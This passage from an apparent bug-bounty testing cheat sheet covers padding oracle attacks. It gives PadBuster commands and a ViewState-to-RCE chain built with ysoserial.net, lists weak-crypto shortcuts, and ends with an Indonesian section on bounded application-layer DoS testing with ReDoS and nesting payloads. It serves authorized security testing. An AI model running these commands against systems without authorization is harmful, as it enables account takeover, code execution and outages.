200 + same body  =  Not exploitable (or oracle is timing-based, much slower attack)
```

### Mechanics (one-paragraph version)
CBC decryption: `plaintext_block_n = decrypt(ciphertext_block_n) XOR ciphertext_block_{n-1}`. By **mutating block_{n-1}** one byte at a time and observing whether padding validates on `block_n`, an attacker recovers `decrypt(block_n)` byte-by-byte (256 tries per byte; 16 bytes per block = ~4096 requests). Same primitive lets you **forge** any plaintext: given known mapping for one block, compute the ciphertext that decrypts to your target.

### PadBuster — Decrypt and Forge

```bash
# Install
gem install padbuster
# or: git clone https://github.com/AonCyberLabs/PadBuster && cd PadBuster

# DECRYPT mode — recover plaintext of a cookie
padbuster https://target.com/page CIPHERTEXT 16 \
  --cookies "auth=CIPHERTEXT" \
  --encoding 0    # 0=base64, 1=lower hex, 2=upper hex, 3=base64+url-safe

# ENCRYPT mode — forge ciphertext for a chosen plaintext
padbuster https://target.com/page CIPHERTEXT 16 \
  --cookies "auth=CIPHERTEXT" \
  --plaintext "user=admin&role=root"
```

Switches that matter when the oracle is noisy:
- `-error "Internal Server Error"` — explicit signature string for "bad padding"
- `--prefix "known_block"` — if you know a leading plaintext block, anchor against it
- `--no-iv` — when IV is part of the cookie (some implementations strip it)

### ASP.NET ViewState — Padding Oracle to RCE Chain (CVE-2010-3332 lineage)
The crown-jewel target. If `__VIEWSTATE` validation/decryption is CBC and leaks padding errors, the chain is:

```
1. Capture __VIEWSTATE from any page (form hidden field, view-source)
2. Run PadBuster against the page that processes the postback -> recover machineKey-equivalent oracle
3. Use ysoserial.net to build a ViewState payload that triggers .NET deserialization gadget:
     ysoserial.exe -p ViewState -g TextFormattingRunProperties \
       -c "powershell ..." --decrypt KEY --validationkey KEY \
       --validationalg HMACSHA256 --decryptionalg AES
4. Submit forged __VIEWSTATE in POST -> RCE under app pool identity
```

Cheaper variant when machineKey is leaked elsewhere (web.config exposure via path traversal, `/elmah.axd`, `/trace.axd`, `.git/` exposure): skip PadBuster, jump straight to ysoserial.net.

### Bonus — Weak Crypto Quick Wins (no padding oracle needed)

```
ECB mode detection
  Encrypt repeated plaintext: AAAAAAAAAAAAAAAAAAAAAAAAAAAA (32 A's, two 16-byte blocks)
  If ciphertext blocks are IDENTICAL bytes -> ECB confirmed -> block-swap / replay attacks viable

Weak password hash
  hashid <hash>  ->  identifies algorithm (MD5/SHA1/bcrypt/etc.)
  MD5/SHA1 unsalted + leaked user table -> crackstation.net / hashcat -m 0 / -m 100

"Base64 as encryption"
  Cookie that decodes via base64 to readable JSON / key=value pairs = no actual encryption
  Modify the plaintext, re-encode, submit -> privilege change with zero cryptanalysis

Static IV / Reused nonce (CBC or GCM)
  Two ciphertexts of equal length with byte-identical leading blocks -> likely static IV
  Allows known-plaintext attacks and bit-flipping on the first block
```


### Chains That Pay
```
Padding oracle on session cookie -> decrypt -> forge admin cookie               Critical (ATO)
ViewState padding oracle -> ysoserial.net deserialization gadget -> RCE         Critical
Padding oracle on opaque state param -> tampered state survives integrity check Medium/High
ECB block-swap on encrypted cookie -> role escalation                           High
Weak hash + small user table leak -> password recovery                          High
"Base64 as encryption" cookie -> tamper plaintext -> privilege change           High
Padding oracle confirmed, no forge path applicable (read-only data)             Medium (info disclosure)
Padding oracle suspected but only timing differential (no status/length diff)   Low/Info (chain only)
```

### Triage
```
1-byte flip on cookie -> 500, PadBuster confirms decryption/forge end-to-end    Critical
ViewState padding oracle + ysoserial RCE PoC                                    Critical
ECB block repetition detected + structured data + working swap attack           High
Weak hash + actual password recovery in PoC                                     High
"Base64 as encryption" + working privilege change PoC                           High
Crypto oracle suspected but no working tamper/decrypt PoC                       N/A (chain only)
```
## 27. APP-LAYER DOS (bukan network DDoS) ⏱️

> **Scope nuance:** yang OOS adalah **network/transport-layer DoS** (volumetric,
> SYN/packet flood, layer 4). **Application-layer DoS IN SCOPE**: satu/beberapa
> request yang menghabiskan CPU/memori/koneksi/queue secara tidak proporsional.

### Kelas
| Kelas | Contoh | Deteksi |
|---|---|---|
| ReDoS / algorithmic complexity | email regex, URL parser, search/sort, slug/filename | payload `(a+)+$`, `a@a!`, 10k `a`; ukur TTFB |
| Unbounded width/pagination | array tags/links/images/ids 1k–10k+, `limit`/`pageSize` raksasa | request size vs TTFB; 5xx/timeout |
| Depth/nesting | JSON/XML 100–10k level, nested GraphQL | parser error/5xx/stack overflow |
| Type confusion/numeric | `[]`/`{}`/`true`/`1e309`/`2^63` pada int/ID | 5xx/panic/reset, bukan 400 |
| Decompression/zip bomb | 3MF/zip/image/office kecil -> mengembang besar | task time/memori; bounded |
| Shared-resource contention | row lock, queue, worker pool, cache, search index | A heavy + B small |
| Cache stampede/expensive query | query unik/regex/wildcard | TTFB endpoint lain |
| Quadratic form parsing | RSC `$K` pointer × field (CVE-2026-23870): 10k×10k ~900KB | TTFB naik; endpoint lain ikut lambat |

### Bounded rules (WAJIB)
- 1–2 request per hipotesis, timeout 10s, stop jika >5s; no flood/parallel massal.
- Ukur TTFB vs upload (`curl -w time_starttransfer`), bukan total.
- Cross-account: A heavy, B small saat A berjalan. B lambat/5xx = shared (A:H); B normal = self-DoS (Low/N-A).
- Host vs fungsi: endpoint lain tetap 200 + hanya fungsi berat lambat = functional DoS; jangan klaim host-wide A:H.
- Jangan kirim zip bomb/huge payload yang bisa mematikan service; stop di threshold.
- Evidence: status/TTFB/req size/task time/delta B/catatan tidak flooding.

### CVSS & triage
- `A:H` hanya jika lintas user/shared/queue macet atau satu request membuat service 5xx.
- Self-DoS/feature slowness = Low/N-A.
- Network flooding = OOS, jangan dilaporkan.
- PoC wajib: akun test sendiri, marker `poc-`, cleanup.

### Real paid examples
- ReDoS di email validation / search (HackerOne reports; sering Medium 5.3–6.5).
- Unbounded array/pagination -> worker/DB exhaustion (Medium).
- Zip bomb / 3MF processing -> worker OOM (High jika shared queue).
- Single-request 5xx/panic pada type confusion -> Medium jika service-wide.

> Catatan: app-layer DoS sering ditolak bukan karena OOS, tapi karena tidak ada
> bukti cross-user/shared impact. Uji A heavy + B small dan TTFB sebelum lapor.
